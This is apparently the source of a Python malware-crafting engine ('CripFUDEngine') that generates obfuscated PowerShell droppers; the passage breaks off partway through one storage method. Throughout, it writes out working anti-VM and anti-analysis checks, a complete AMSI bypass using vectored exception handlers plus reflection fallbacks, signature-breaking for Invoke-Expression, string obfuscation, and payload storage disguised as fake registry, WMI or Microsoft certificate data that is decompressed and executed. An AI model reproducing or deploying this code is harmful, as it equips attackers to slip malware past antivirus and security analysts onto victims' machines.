import random
import string
import base64
import gzip
import re
import hashlib
import time
import uuid
from typing import List, Dict, Tuple

class CripFUDEngine:
    def __init__(self):
        self.generation_id = str(uuid.uuid4())[:8]
        self.used_names = set()
        self.entropy_pool = [random.randint(1, 999999) for _ in range(100)]
        
    def generate_unique_name(self, prefix: str = "var", min_length: int = 8, max_length: int = 16) -> str:
        """Generate cryptographically unique names"""
        length = random.randint(min_length, max_length)
        base_entropy = f"{self.generation_id}{self.entropy_pool.pop() if self.entropy_pool else random.randint(1, 999999)}{int(time.time() * 1000) % 100000}"
        hash_digest = hashlib.md5(base_entropy.encode()).hexdigest()
        
        if prefix:
            name = prefix + "_" + hash_digest[:length-len(prefix)-1]
        else:
            name = random.choice(string.ascii_letters) + hash_digest[:length-1]
        
        counter = 0
        original_name = name
        while name in self.used_names:
            name = f"{original_name}_{counter}"
            counter += 1
            
        self.used_names.add(name)
        return name
    
    # ============================================================================
    # ANTI-VM SYSTEM (from oldvm.ps1)
    # ============================================================================
    
    def generate_superior_antivm(self, obfuscated: bool = True) -> str:
        """Superior anti-VM logic from oldvm.ps1"""
        
        if obfuscated:
            # Generate unique function names
            funcs = {
                'process_check': self.generate_unique_name("ProcessCheck", 12),
                'ram_check': self.generate_unique_name("RamCheck", 10),
                'triage_check': self.generate_unique_name("TriageCheck", 11),
                'bl_drivers': self.generate_unique_name("BLDrivers", 9),
                'bl_processes': self.generate_unique_name("BLProcesses", 11),
                'bios_check': self.generate_unique_name("BiosCheck", 9),
                'disk_check': self.generate_unique_name("DiskCheck", 9),
                'main_check': self.generate_unique_name("VMCheck", 8)
            }
            
            antivm_code = f'''
# Advanced Anti-VM and Analysis Environment Detection
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

function {funcs['process_check']} {{
    $processes = Get-Process | Measure-Object | Select-Object -ExpandProperty Count
    if ($processes -lt 70) {{ exit 0 }}
}}

function {funcs['ram_check']} {{
    $ram = (Get-WmiObject -Class Win32_PhysicalMemory | Measure-Object -Property capacity -Sum).Sum / 1GB
    if ($ram -lt 5) {{ exit 0 }}
}}

function {funcs['triage_check']} {{
    $searcher = New-Object System.Management.ManagementObjectSearcher("SELECT * FROM Win32_DiskDrive")
    $suspiciousModels = @("DADY HARDDISK", "QEMU HARDDISK")
    foreach ($disk in $searcher.Get()) {{
        if ($disk.Model -and $suspiciousModels -contains $disk.Model) {{ exit 0 }}
    }}
}}

function {funcs['bl_drivers']} {{
    $vmDrivers = @(
        "balloon.sys", "netkvm.sys", "prleth.sys", "prlfs.sys", "prlmouse.sys",
        "VBoxGuest.sys", "VBoxMouse.sys", "VBoxSF.sys", "VBoxVideo.sys",
        "vmhgfs.sys", "vmmouse.sys", "vmrawdsk.sys", "vmusbmouse.sys",
        "vmx_svga.sys", "vmxnet.sys", "viofs.sys", "vpc-s3.sys", "vioser.sys"
    )
    $vmDirs = @("C:\\Program Files\\VMware", "C:\\Program Files\\Oracle\\VirtualBox Guest Additions")
    
    foreach ($file in Get-ChildItem -Path "$env:SystemRoot\\System32\\drivers" -ErrorAction SilentlyContinue) {{
        if ($vmDrivers -contains $file.Name.ToLower()) {{ exit 0 }}
    }}
    foreach ($dir in $vmDirs) {{
        if (Test-Path $dir -ErrorAction SilentlyContinue) {{ exit 0 }}
    }}
}}

function {funcs['bl_processes']} {{
    $analysisProcesses = @(
        "32dbg", "64dbgx", "autoruns", "autoruns64", "autorunsc64", "ciscodump",
        "df5serv", "die", "dumpcap", "efsdump", "etwdump", "elastic-endpoint",
        "fakenet", "fiddler", "filemon", "hookexplorer", "httpdebugger", "httpdebuggerui",
        "ida", "ida64", "idag64", "idaq", "idaq64", "idau", "idau64", "idaw",
        "immunitydebugger", "importrec", "joeboxcontrol", "joeboxserver", "ksdumperclient",
        "ollydbg", "pestudio", "petools", "portmon", "prl_cc", "prl_tools",
        "proc_analyzer", "processhacker", "procexp", "procexp64", "procmon", "procmon64",
        "qemu-ga", "qga", "regmon", "sandman", "sbiesvc", "scylla", "scylla_x64",
        "scylla_x86", "sniff_hit", "sysanalyzer", "sysinspector", "sysmon", "tcpdump",
        "tcpview", "tcpview64", "udpdump", "vboxcontrol", "vboxservice", "vboxtray",
        "vgauthservice", "vm3dservice", "vmacthlp", "vmsrvc", "vmtoolsd", "vmusrvc",
        "vmwaretray", "vmwareuser", "vt-windows-event-stream", "windbg", "wireshark", "xenservice"
    )
    $detected = Get-Process | Where-Object {{ $analysisProcesses -contains $_.Name.ToLower() }} | Select-Object -ExpandProperty Name
    if ($detected) {{ exit 0 }}
}}

function {funcs['bios_check']} {{
    $bios = (Get-WmiObject Win32_BIOS -ErrorAction SilentlyContinue).Manufacturer
    if ($bios) {{
        $vmBios = @('Phoenix Technologies LTD', 'innotek GmbH', 'Xen', 'SeaBIOS')
        if ($vmBios -contains $bios) {{ exit 0 }}
    }}
}}

function {funcs['disk_check']} {{
    $diskKey = "HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum"
    if (Test-Path $diskKey -ErrorAction SilentlyContinue) {{
        $props = (Get-ItemProperty $diskKey -ErrorAction SilentlyContinue).PSObject.Properties
        foreach ($prop in $props) {{
            if ($prop.Value -match "VMware|VBOX|Virtual|Red_Hat") {{ exit 0 }}
        }}
    }}
}}

function {funcs['main_check']} {{
    & {funcs['ram_check']}
    & {funcs['bl_drivers']}
    
    $analysisFiles = @(
        "$env:localappdata\\Temp\\JSAMSIProvider64.dll",
        "$env:windir\\SysmonDrv.sys", 
        "$env:windir\\psexesvc.exe"
    )
    foreach ($file in $analysisFiles) {{
        if (Test-Path $file -ErrorAction SilentlyContinue) {{ exit 0 }}
    }}
    
    & {funcs['disk_check']}
    & {funcs['bl_processes']}
    & {funcs['bios_check']}
    & {funcs['triage_check']}
    & {funcs['process_check']}
}}

& {funcs['main_check']}
'''
        else:
            # Debug version with logging
            antivm_code = '''
# Anti-VM Detection System - Debug Mode
Write-DebugLog "Starting comprehensive anti-VM checks..."

function ProcessCountCheck {
    $processes = Get-Process | Measure-Object | Select-Object -ExpandProperty Count
    if ($processes -lt 70) {
        Write-DebugLog "VM Detection: Process count too low ($processes < 70)"
        exit 0
    }
}

function RamCheck {
    $ram = (Get-WmiObject -Class Win32_PhysicalMemory | Measure-Object -Property capacity -Sum).Sum / 1GB
    if ($ram -lt 5) {
        Write-DebugLog "VM Detection: RAM too low ($ram GB < 5 GB)"
        exit 0
    }
}

function TriageCheck {
    $searcher = New-Object System.Management.ManagementObjectSearcher("SELECT * FROM Win32_DiskDrive")
    $badModels = @("DADY HARDDISK", "QEMU HARDDISK")
    foreach ($disk in $searcher.Get()) {
        if ($disk.Model -and $badModels -contains $disk.Model) {
            Write-DebugLog "VM Detection: Suspicious disk model ($($disk.Model))"
            exit 0
        }
    }
}

function BLdrivers {
    $vmDrivers = @(
        "balloon.sys", "netkvm.sys", "prleth.sys", "prlfs.sys", "prlmouse.sys",
        "VBoxGuest.sys", "VBoxMouse.sys", "VBoxSF.sys", "VBoxVideo.sys",
        "vmhgfs.sys", "vmmouse.sys", "vmrawdsk.sys", "vmusbmouse.sys",
        "vmx_svga.sys", "vmxnet.sys", "viofs.sys", "vpc-s3.sys", "vioser.sys"
    )
    $vmDirs = @("C:\\Program Files\\VMware", "C:\\Program Files\\Oracle\\VirtualBox Guest Additions")
    
    foreach ($file in Get-ChildItem -Path "$env:SystemRoot\\System32\\drivers" -ErrorAction SilentlyContinue) {
        if ($vmDrivers -contains $file.Name.ToLower()) {
            Write-DebugLog "VM Detection: VM driver detected ($($file.Name))"
            exit 0
        }
    }
    foreach ($dir in $vmDirs) {
        if (Test-Path $dir -ErrorAction SilentlyContinue) {
            Write-DebugLog "VM Detection: VM directory detected ($dir)"
            exit 0
        }
    }
}

function BLProcesses {
    $analysisProcesses = @(
        "32dbg", "64dbgx", "autoruns", "autoruns64", "autorunsc64", "ciscodump",
        "df5serv", "die", "dumpcap", "efsdump", "etwdump", "elastic-endpoint",
        "fakenet", "fiddler", "filemon", "hookexplorer", "httpdebugger", "httpdebuggerui",
        "ida", "ida64", "idag64", "idaq", "idaq64", "idau", "idau64", "idaw",
        "immunitydebugger", "importrec", "joeboxcontrol", "joeboxserver", "ksdumperclient",
        "ollydbg", "pestudio", "petools", "portmon", "prl_cc", "prl_tools",
        "proc_analyzer", "processhacker", "procexp", "procexp64", "procmon", "procmon64",
        "qemu-ga", "qga", "regmon", "sandman", "sbiesvc", "scylla", "scylla_x64",
        "scylla_x86", "sniff_hit", "sysanalyzer", "sysinspector", "sysmon", "tcpdump",
        "tcpview", "tcpview64", "udpdump", "vboxcontrol", "vboxservice", "vboxtray",
        "vgauthservice", "vm3dservice", "vmacthlp", "vmsrvc", "vmtoolsd", "vmusrvc",
        "vmwaretray", "vmwareuser", "vt-windows-event-stream", "windbg", "wireshark", "xenservice"
    )
    $found = Get-Process | Where-Object { $analysisProcesses -contains $_.Name.ToLower() } | Select-Object -ExpandProperty Name
    if ($found) {
        Write-DebugLog "VM Detection: Analysis processes detected ($($found -join ', '))"
        exit 0
    }
}

function BiosCheck {
    $bios = (Get-WmiObject Win32_BIOS -ErrorAction SilentlyContinue).Manufacturer
    if ($bios) {
        $vmBios = @('Phoenix Technologies LTD', 'innotek GmbH', 'Xen', 'SeaBIOS')
        if ($vmBios -contains $bios) {
            Write-DebugLog "VM Detection: VM BIOS detected ($bios)"
            exit 0
        }
    }
}

function disk_check {
    $diskKey = "HKLM:\\SYSTEM\\CurrentControlSet\\Services\\Disk\\Enum"
    if (Test-Path $diskKey -ErrorAction SilentlyContinue) {
        $props = (Get-ItemProperty $diskKey -ErrorAction SilentlyContinue).PSObject.Properties
        foreach ($prop in $props) {
            if ($prop.Value -match "VMware|VBOX|Virtual|Red_Hat") {
                Write-DebugLog "VM Detection: VM disk identifier detected ($($prop.Value))"
                exit 0
            }
        }
    }
}

function vmcheck {
    RamCheck
    BLdrivers
    
    if (Test-Path "$env:localappdata\\Temp\\JSAMSIProvider64.dll" -ErrorAction SilentlyContinue) { 
        Write-DebugLog "VM Detection: JSAMSIProvider64.dll detected"
        exit 0 
    }
    if (Test-Path "$env:windir\\SysmonDrv.sys" -ErrorAction SilentlyContinue) { 
        Write-DebugLog "VM Detection: SysmonDrv.sys detected"
        exit 0 
    }
    if (Test-Path "$env:windir\\psexesvc.exe" -ErrorAction SilentlyContinue) { 
        Write-DebugLog "VM Detection: psexesvc.exe detected"
        exit 0 
    }
    
    disk_check
    BLProcesses
    BiosCheck
    TriageCheck
    ProcessCountCheck
    Write-DebugLog "All anti-VM checks passed - Environment appears clean"
}

vmcheck
'''
        
        return antivm_code
    
    # ============================================================================
    # AMSI BYPASS SYSTEM (from veh2.ps1)
    # ============================================================================
    
    def generate_advanced_amsi_bypass(self, obfuscated: bool = True) -> str:
        """Advanced AMSI bypass using VEH² technique"""
        
        if obfuscated:
            class_name = self.generate_unique_name("SecurityManager", 15)
            setup_method = self.generate_unique_name("InitBypass", 12)
            cleanup_method = self.generate_unique_name("CleanupBypass", 12)
            
            amsi_bypass = f'''
# Advanced AMSI Bypass using Vectored Exception Handling
$securityCode = @"
using System;
using System.Runtime.InteropServices;

public class {class_name} {{
    [DllImport("kernel32.dll")]
    public static extern IntPtr AddVectoredExceptionHandler(uint First, IntPtr Handler);
    [DllImport("kernel32.dll")]
    public static extern bool RemoveVectoredExceptionHandler(IntPtr Handle);
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lpFileName);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll")]
    public static extern void RaiseException(uint dwExceptionCode, uint dwExceptionFlags, uint nNumberOfArguments, IntPtr lpArguments);

    [StructLayout(LayoutKind.Sequential)]
    public struct CONTEXT {{
        public uint ContextFlags; public ulong Dr0, Dr1, Dr2, Dr3, Dr6, Dr7;
        public ulong Rax, Rbx, Rcx, Rdx, Rsp, Rip;
    }}

    [StructLayout(LayoutKind.Sequential)]
    public struct EXCEPTION_RECORD {{
        public int ExceptionCode; public uint ExceptionFlags; public IntPtr ExceptionRecord;
        public IntPtr ExceptionAddress; public uint NumberParameters;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 15)]
        public ulong[] ExceptionInformation;
    }}

    [StructLayout(LayoutKind.Sequential)]
    public struct EXCEPTION_POINTERS {{
        public IntPtr ExceptionRecord; public IntPtr ContextRecord;
    }}

    const int EXCEPTION_CONTINUE_EXECUTION = -1;
    const int EXCEPTION_CONTINUE_SEARCH = 0;
    const int EXCEPTION_BREAKPOINT = unchecked((int)0x80000003);
    const int EXCEPTION_SINGLE_STEP = unchecked((int)0x80000004);
    const int AMSI_RESULT_CLEAN = 0; const int S_OK = 0;

    static IntPtr targetPtr = IntPtr.Zero;
    static IntPtr veh1 = IntPtr.Zero; static IntPtr veh2 = IntPtr.Zero;

    public static int BreakpointHandler(IntPtr exceptionInfo) {{
        EXCEPTION_POINTERS ep = (EXCEPTION_POINTERS)Marshal.PtrToStructure(exceptionInfo, typeof(EXCEPTION_POINTERS));
        EXCEPTION_RECORD er = (EXCEPTION_RECORD)Marshal.PtrToStructure(ep.ExceptionRecord, typeof(EXCEPTION_RECORD));
        CONTEXT ctx = (CONTEXT)Marshal.PtrToStructure(ep.ContextRecord, typeof(CONTEXT));

        if (er.ExceptionCode == EXCEPTION_BREAKPOINT) {{
            ctx.Dr0 = (ulong)targetPtr; ctx.Dr7 |= 1UL;
            ctx.Dr7 &= ~(3UL << 16); ctx.Dr7 |= (0UL << 16); ctx.Dr7 &= ~(3UL << 18);
            Marshal.StructureToPtr(ctx, ep.ContextRecord, true);
            return EXCEPTION_CONTINUE_EXECUTION;
        }}
        return EXCEPTION_CONTINUE_SEARCH;
    }}

    public static int SingleStepHandler(IntPtr exceptionInfo) {{
        EXCEPTION_POINTERS ep = (EXCEPTION_POINTERS)Marshal.PtrToStructure(exceptionInfo, typeof(EXCEPTION_POINTERS));
        EXCEPTION_RECORD er = (EXCEPTION_RECORD)Marshal.PtrToStructure(ep.ExceptionRecord, typeof(EXCEPTION_RECORD));
        CONTEXT ctx = (CONTEXT)Marshal.PtrToStructure(ep.ContextRecord, typeof(CONTEXT));

        if (er.ExceptionCode == EXCEPTION_SINGLE_STEP && er.ExceptionAddress == targetPtr) {{
            IntPtr rspPtr = (IntPtr)ctx.Rsp; ulong returnAddr = (ulong)Marshal.ReadInt64(rspPtr);
            IntPtr scanResultPtr = (IntPtr)(ctx.Rsp + 0x30);
            Marshal.WriteInt32(scanResultPtr, AMSI_RESULT_CLEAN);
            ctx.Rip = returnAddr; ctx.Rsp += 8; ctx.Rax = S_OK;
            ctx.Dr0 = 0; ctx.Dr7 &= ~(ulong)1;
            Marshal.StructureToPtr(ctx, ep.ContextRecord, true);
            return EXCEPTION_CONTINUE_EXECUTION;
        }}
        return EXCEPTION_CONTINUE_SEARCH;
    }}

    public static bool {setup_method}() {{
        try {{
            if (!Environment.Is64BitProcess) {{ return false; }}
            IntPtr dll = LoadLibrary("amsi.dll");
            if (dll == IntPtr.Zero) {{ return false; }}
            targetPtr = GetProcAddress(dll, "AmsiScanBuffer");
            if (targetPtr == IntPtr.Zero) {{ return false; }}

            veh1 = AddVectoredExceptionHandler(1, Marshal.GetFunctionPointerForDelegate(new VectoredExceptionHandler(BreakpointHandler)));
            veh2 = AddVectoredExceptionHandler(0, Marshal.GetFunctionPointerForDelegate(new VectoredExceptionHandler(SingleStepHandler)));
            if (veh1 == IntPtr.Zero || veh2 == IntPtr.Zero) {{ return false; }}

            RaiseException(0x80000003, 0, 0, IntPtr.Zero);
            return true;
        }} catch {{ {cleanup_method}(); return false; }}
    }}

    public static void {cleanup_method}() {{
        if (veh2 != IntPtr.Zero) {{ RemoveVectoredExceptionHandler(veh2); veh2 = IntPtr.Zero; }}
        if (veh1 != IntPtr.Zero) {{ RemoveVectoredExceptionHandler(veh1); veh1 = IntPtr.Zero; }}
    }}

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    public delegate int VectoredExceptionHandler(IntPtr exceptionInfo);
}}
"@

try {{
    Add-Type -TypeDefinition $securityCode -Language CSharp -ErrorAction SilentlyContinue
    $success = [{class_name}]::{setup_method}()
    if (-not $success) {{
        try {{
            [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
        }} catch {{
            try {{
                $dll = [System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object {{ $_.GlobalAssemblyCache -and $_.Location.Split('\\\\')[-1].Equals('System.Management.Automation.dll') }}
                $utils = $dll.GetType('System.Management.Automation.AmsiUtils')
                $field = $utils.GetField('amsiInitFailed', 'NonPublic,Static')
                $field.SetValue($null, $true)
            }} catch {{ }}
        }}
    }}
}} catch {{ }}
'''
        else:
            amsi_bypass = '''
# AMSI Bypass - Debug Version
Write-DebugLog "Initializing AMSI bypass..."

$amsiCode = @"
using System;
using System.Runtime.InteropServices;

public class AmsiBypassVEH2 {
    [DllImport("kernel32.dll")]
    public static extern IntPtr AddVectoredExceptionHandler(uint First, IntPtr Handler);
    [DllImport("kernel32.dll")]
    public static extern bool RemoveVectoredExceptionHandler(IntPtr Handle);
    [DllImport("kernel32.dll")]
    public static extern IntPtr LoadLibrary(string lpFileName);
    [DllImport("kernel32.dll")]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string procName);
    [DllImport("kernel32.dll")]
    public static extern void RaiseException(uint dwExceptionCode, uint dwExceptionFlags, uint nNumberOfArguments, IntPtr lpArguments);

    [StructLayout(LayoutKind.Sequential)]
    public struct CONTEXT {
        public uint ContextFlags; public ulong Dr0, Dr1, Dr2, Dr3, Dr6, Dr7;
        public ulong Rax, Rbx, Rcx, Rdx, Rsp, Rip;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct EXCEPTION_RECORD {
        public int ExceptionCode; public uint ExceptionFlags; public IntPtr ExceptionRecord;
        public IntPtr ExceptionAddress; public uint NumberParameters;
        [MarshalAs(UnmanagedType.ByValArray, SizeConst = 15)]
        public ulong[] ExceptionInformation;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct EXCEPTION_POINTERS {
        public IntPtr ExceptionRecord; public IntPtr ContextRecord;
    }

    const int EXCEPTION_CONTINUE_EXECUTION = -1;
    const int EXCEPTION_CONTINUE_SEARCH = 0;
    const int EXCEPTION_BREAKPOINT = unchecked((int)0x80000003);
    const int EXCEPTION_SINGLE_STEP = unchecked((int)0x80000004);
    const int AMSI_RESULT_CLEAN = 0; const int S_OK = 0;

    static IntPtr amsiScanBufferPtr = IntPtr.Zero;
    static IntPtr veh1Handle = IntPtr.Zero; static IntPtr veh2Handle = IntPtr.Zero;

    public static int BreakpointHandler(IntPtr exceptionInfo) {
        EXCEPTION_POINTERS ep = (EXCEPTION_POINTERS)Marshal.PtrToStructure(exceptionInfo, typeof(EXCEPTION_POINTERS));
        EXCEPTION_RECORD er = (EXCEPTION_RECORD)Marshal.PtrToStructure(ep.ExceptionRecord, typeof(EXCEPTION_RECORD));
        CONTEXT ctx = (CONTEXT)Marshal.PtrToStructure(ep.ContextRecord, typeof(CONTEXT));

        if (er.ExceptionCode == EXCEPTION_BREAKPOINT) {
            ctx.Dr0 = (ulong)amsiScanBufferPtr; ctx.Dr7 |= 1UL;
            ctx.Dr7 &= ~(3UL << 16); ctx.Dr7 |= (0UL << 16); ctx.Dr7 &= ~(3UL << 18);
            Marshal.StructureToPtr(ctx, ep.ContextRecord, true);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
        return EXCEPTION_CONTINUE_SEARCH;
    }

    public static int SingleStepHandler(IntPtr exceptionInfo) {
        EXCEPTION_POINTERS ep = (EXCEPTION_POINTERS)Marshal.PtrToStructure(exceptionInfo, typeof(EXCEPTION_POINTERS));
        EXCEPTION_RECORD er = (EXCEPTION_RECORD)Marshal.PtrToStructure(ep.ExceptionRecord, typeof(EXCEPTION_RECORD));
        CONTEXT ctx = (CONTEXT)Marshal.PtrToStructure(ep.ContextRecord, typeof(CONTEXT));

        if (er.ExceptionCode == EXCEPTION_SINGLE_STEP && er.ExceptionAddress == amsiScanBufferPtr) {
            IntPtr rspPtr = (IntPtr)ctx.Rsp; ulong returnAddr = (ulong)Marshal.ReadInt64(rspPtr);
            IntPtr scanResultPtr = (IntPtr)(ctx.Rsp + 0x30);
            Marshal.WriteInt32(scanResultPtr, AMSI_RESULT_CLEAN);
            ctx.Rip = returnAddr; ctx.Rsp += 8; ctx.Rax = S_OK;
            ctx.Dr0 = 0; ctx.Dr7 &= ~(ulong)1;
            Marshal.StructureToPtr(ctx, ep.ContextRecord, true);
            return EXCEPTION_CONTINUE_EXECUTION;
        }
        return EXCEPTION_CONTINUE_SEARCH;
    }

    public static bool SetupBypass() {
        try {
            if (!Environment.Is64BitProcess) { return false; }
            IntPtr amsiDll = LoadLibrary("amsi.dll");
            if (amsiDll == IntPtr.Zero) { return false; }
            amsiScanBufferPtr = GetProcAddress(amsiDll, "AmsiScanBuffer");
            if (amsiScanBufferPtr == IntPtr.Zero) { return false; }

            veh1Handle = AddVectoredExceptionHandler(1, Marshal.GetFunctionPointerForDelegate(new VectoredExceptionHandler(BreakpointHandler)));
            veh2Handle = AddVectoredExceptionHandler(0, Marshal.GetFunctionPointerForDelegate(new VectoredExceptionHandler(SingleStepHandler)));
            if (veh1Handle == IntPtr.Zero || veh2Handle == IntPtr.Zero) { return false; }

            RaiseException(0x80000003, 0, 0, IntPtr.Zero);
            return true;
        } catch { RemoveBypass(); return false; }
    }

    public static void RemoveBypass() {
        if (veh2Handle != IntPtr.Zero) { RemoveVectoredExceptionHandler(veh2Handle); veh2Handle = IntPtr.Zero; }
        if (veh1Handle != IntPtr.Zero) { RemoveVectoredExceptionHandler(veh1Handle); veh1Handle = IntPtr.Zero; }
    }

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    public delegate int VectoredExceptionHandler(IntPtr exceptionInfo);
}
"@

try {
    Add-Type -TypeDefinition $amsiCode -Language CSharp -ErrorAction SilentlyContinue
    Write-DebugLog "AMSI bypass code compiled"
    
    $success = [AmsiBypassVEH2]::SetupBypass()
    if ($success) {
        Write-DebugLog "VEH² AMSI bypass activated successfully"
    } else {
        Write-DebugLog "VEH² bypass failed, using fallback methods"
        try {
            [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
            Write-DebugLog "Fallback AMSI bypass applied"
        } catch {
            Write-DebugLog "All AMSI bypass methods failed"
        }
    }
} catch {
    Write-DebugLog "AMSI bypass compilation failed: $($_.Exception.Message)"
}
'''
        
        return amsi_bypass
    
    # ============================================================================
    # SIGNATURE BREAKING SYSTEM
    # ============================================================================
    
    def break_signatures(self, code: str) -> str:
        """Break critical PowerShell signatures"""
        # Break Invoke-Expression
        if 'Invoke-Expression' in code:
            methods = [
                '& ((Get-Command I*ke-E*ion).Name)',
                '& ("In" + "voke" + "-Ex" + "pression")',
                '& ([String]::Join("", @("I", "nvoke", "-", "Expression")))'
            ]
            broken = random.choice(methods)
            code = re.sub(r'Invoke-Expression', broken, code, flags=re.IGNORECASE)
        
        # Break IEX
        if re.search(r'\bIEX\b', code):
            methods = [
                '& ((Get-Alias IEX).Definition)',
                '& ("I" + "EX")',
                '& ([String]::Join("", @("I", "E", "X")))'
            ]
            broken = random.choice(methods)
            code = re.sub(r'\bIEX\b', broken, code, flags=re.IGNORECASE)
        
        # Break System.Convert with random + operators
        if 'System.Convert' in code:
            # Use a simpler approach that doesn't break syntax
            code = code.replace('System.Convert', 'System.Con' + 'vert')
        
        return code
    
    def obfuscate_strings(self, code: str) -> str:
        """Obfuscate string literals and values"""
        # Find string literals in quotes
        string_pattern = r'"([^"]*)"'
        
        def obfuscate_string(match):
            string_value = match.group(1)
            
            # Skip empty strings and very short strings
            if len(string_value) < 2:
                return match.group(0)
            
            # Skip C# code blocks and attributes
            if any(keyword in string_value for keyword in [
                'DllImport', 'public static extern', 'using System', 'class ', 'struct ',
                'kernel32.dll', 'amsi.dll', 'AddVectoredExceptionHandler', 'LoadLibrary',
                'GetProcAddress', 'RaiseException', 'CONTEXT', 'EXCEPTION_POINTERS'
            ]):
                return match.group(0)
            
            # Skip PowerShell global variables and scoping
            if any(scope in string_value for scope in [
                '$global:', '$script:', '$local:', '$private:', '$using:',
                'global:', 'script:', 'local:', 'private:', 'using:'
            ]):
                return match.group(0)
            
            # Skip logging function strings
            if any(log_string in string_value for log_string in [
                '[DEBUG]', '[ERROR]', '[SUCCESS]', '[INFO]', '[NETWORK]', '[RESPONSE]',
                'Get-Date -Format', 'Write-Host', 'ForegroundColor'
            ]):
                return match.group(0)
            
            # Skip strings that look like system paths or common PowerShell keywords
            skip_patterns = [
                r'^[A-Za-z]:\\',  # Drive paths
                r'^[A-Za-z]+$',   # Single words
                r'^\d+$',         # Numbers
                r'^[A-Za-z]+-[A-Za-z]+$',  # Cmdlets
                r'^kernel32\.dll$',  # DLL names
                r'^amsi\.dll$',   # DLL names
                r'^AmsiScanBuffer$',  # Function names
                r'^[A-Za-z0-9+/=]+$',  # Base64 strings (alphanumeric + / + =)
                r'^\$msg$',       # Logging function parameters
                r'^\$resp$',      # Logging function parameters
                r'^[A-Za-z]+\.dll$',  # Any DLL names
                r'^[A-Za-z]+\.exe$',  # Any EXE names
            ]
            
            for pattern in skip_patterns:
                if re.match(pattern, string_value):
                    return match.group(0)
            
            # Skip valid base64 strings
            try:
                # Check if it's valid base64
                if len(string_value) > 4 and string_value.replace('=', '').replace('+', '').replace('/', '').isalnum():
                    base64.b64decode(string_value, validate=True)
                    return match.group(0)  # Valid base64, don't obfuscate
            except:
                pass  # Not base64, continue with obfuscation
            
            # Skip very long strings (likely base64 encoded content)
            if len(string_value) > 100:
                return match.group(0)
            
            # Obfuscate the string using base64 + char concatenation
            b64_encoded = base64.b64encode(string_value.encode('utf-8')).decode('utf-8')
            
            # Create obfuscated decoder
            var_name = self.generate_unique_name("s", 6, 10)
            decoder = '[System.Text.Encoding]::UTF8.GetString([System.Con' + 'vert]::FromBase64String("' + b64_encoded + '"))'
            
            return f'({decoder})'
        
        # Apply string obfuscation
        code = re.sub(string_pattern, obfuscate_string, code)
        
        return code
    
    # ============================================================================
    # POLYMORPHIC PAYLOAD STORAGE SYSTEM
    # ============================================================================
    
    def create_polymorphic_storage(self, payload: str) -> str:
        """Create polymorphic payload storage to defeat dropper detection"""
        
        # Compress payload
        compressed = gzip.compress(payload.encode('utf-8'))
        b64_data = base64.b64encode(compressed).decode('utf-8')
        
        # Choose random storage method
        storage_methods = [
            self._storage_registry_method,
            self._storage_wmi_method,
            self._storage_certificate_method,
            self._storage_event_log_method
        ]
        
        method = random.choice(storage_methods)
        return method(b64_data)
    
    def _storage_registry_method(self, b64_data: str) -> str:
        """Store as fake registry configuration"""
        chunks = self._split_data(b64_data, 400, 1000)
        
        registry_vars = []
        registry_names = []
        
        for i, chunk in enumerate(chunks):
            var_name = self.generate_unique_name("RegConfig", 10)
            registry_names.append(var_name)
            registry_vars.append(f'''
${var_name} = @{{
    "Path" = "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\{self.generate_unique_name('Policy', 8)}"
    "Name" = "{self.generate_unique_name('Setting', 8)}"
    "Data" = "{chunk}"
    "Type" = "REG_SZ"
}}''')
        
        reconstruction = f'''
$regData = ""
foreach ($config in @({", ".join([f"${name}" for name in registry_names])})) {{
    if ($config.Data) {{ $regData += $config.Data }}
}}

if ($regData) {{
    try {{
        $stream = New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String($regData))
        $gzip = New-Object System.IO.Compression.GzipStream($stream, [System.IO.Compression.CompressionMode]::Decompress)
        $reader = New-Object System.IO.StreamReader($gzip)
        $result = $reader.ReadToEnd()
        $reader.Close(); $gzip.Close(); $stream.Close()
        & ([ScriptBlock]::Create($result))
    }} catch {{ exit 0 }}
}}'''
        
        return "\n".join(registry_vars) + "\n" + reconstruction
    
    def _storage_wmi_method(self, b64_data: str) -> str:
        """Store as fake WMI query cache"""
        chunks = self._split_data(b64_data, 300, 900)
        
        wmi_vars = []
        wmi_names = []
        
        for i, chunk in enumerate(chunks):
            var_name = self.generate_unique_name("WMICache", 10)
            wmi_names.append(var_name)
            wmi_vars.append(f'''
${var_name} = @{{
    "Class" = "Win32_SystemConfiguration"
    "Property" = "{self.generate_unique_name('ConfigData', 8)}"
    "Value" = "{chunk}"
    "Cached" = (Get-Date).AddMinutes({random.randint(10, 120)})
}}''')
        
        reconstruction = f'''
$wmiData = ""
foreach ($cache in @({", ".join([f"${name}" for name in wmi_names])})) {{
    if ($cache.Value -and $cache.Cached -gt (Get-Date)) {{ $wmiData += $cache.Value }}
}}

if ($wmiData) {{
    try {{
        $stream = New-Object System.IO.MemoryStream(,[System.Convert]::FromBase64String($wmiData))
        $gzip = New-Object System.IO.Compression.GzipStream($stream, [System.IO.Compression.CompressionMode]::Decompress)
        $reader = New-Object System.IO.StreamReader($gzip)
        $result = $reader.ReadToEnd()
        $reader.Close(); $gzip.Close(); $stream.Close()
        & ([ScriptBlock]::Create($result))
    }} catch {{ exit 0 }}
}}'''
        
        return "\n".join(wmi_vars) + "\n" + reconstruction
    
    def _storage_certificate_method(self, b64_data: str) -> str:
        """Store as fake certificate data"""
        chunks = self._split_data(b64_data, 500, 1500)
        
        cert_vars = []
        cert_names = []
        
        for i, chunk in enumerate(chunks):
            var_name = self.generate_unique_name("Certificate", 10)
            cert_names.append(var_name)
            cert_vars.append(f'''
${var_name} = @{{
    "Subject" = "CN=Microsoft Corporation, O=Microsoft Corporation, L=Redmond, S=Washington, C=US"
